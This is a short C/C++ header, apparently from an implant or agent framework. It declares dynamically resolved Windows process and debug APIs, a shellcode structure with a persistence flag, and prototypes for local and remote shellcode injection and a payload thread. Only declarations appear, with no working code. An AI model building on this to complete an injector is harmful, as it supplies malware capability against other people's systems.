#include "crt/vector.h"
#include <windows.h>
#include "core/AgentConfig.h"


typedef BOOL (WINAPI *pCreateProcessW)(
    LPCWSTR               lpApplicationName,
    LPWSTR                lpCommandLine,
    LPSECURITY_ATTRIBUTES lpProcessAttributes,
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    BOOL                  bInheritHandles,
    DWORD                 dwCreationFlags,
    LPVOID                lpEnvironment,
    LPCWSTR               lpCurrentDirectory,
    LPSTARTUPINFOW        lpStartupInfo,
    LPPROCESS_INFORMATION lpProcessInformation);

typedef BOOL (WINAPI *pTerminateProcess)(
    HANDLE hProcess,
    UINT   uExitCode);

typedef BOOL (WINAPI *pCloseHandle)(
    HANDLE hObject);

typedef DWORD (WINAPI *pResumeThread)(
    HANDLE hThread);

typedef DWORD (WINAPI *pWaitForSingleObject)(
    HANDLE hHandle,
    DWORD  dwMilliseconds);
struct ShellCodeData{
    Vector<BYTE> shellcode;
    bool persistence;
};

struct ThreadConfig{
    Vector<BYTE>* shellcode;
    MyWString* targetPath;
    

};


typedef BOOL (WINAPI *pWaitForDebugEvent)(LPDEBUG_EVENT, DWORD);
typedef BOOL (WINAPI *pContinueDebugEvent)(DWORD, DWORD, DWORD);
typedef BOOL (WINAPI *pDebugActiveProcessStop)(DWORD);

bool LocalShellcodeInject(const Vector<BYTE>& shellcode);
bool RemoteShellcodeInject(const Vector<BYTE>& shellcode, const MyWString& targetPath);
DWORD WINAPI PayloadThread(LPVOID Param);


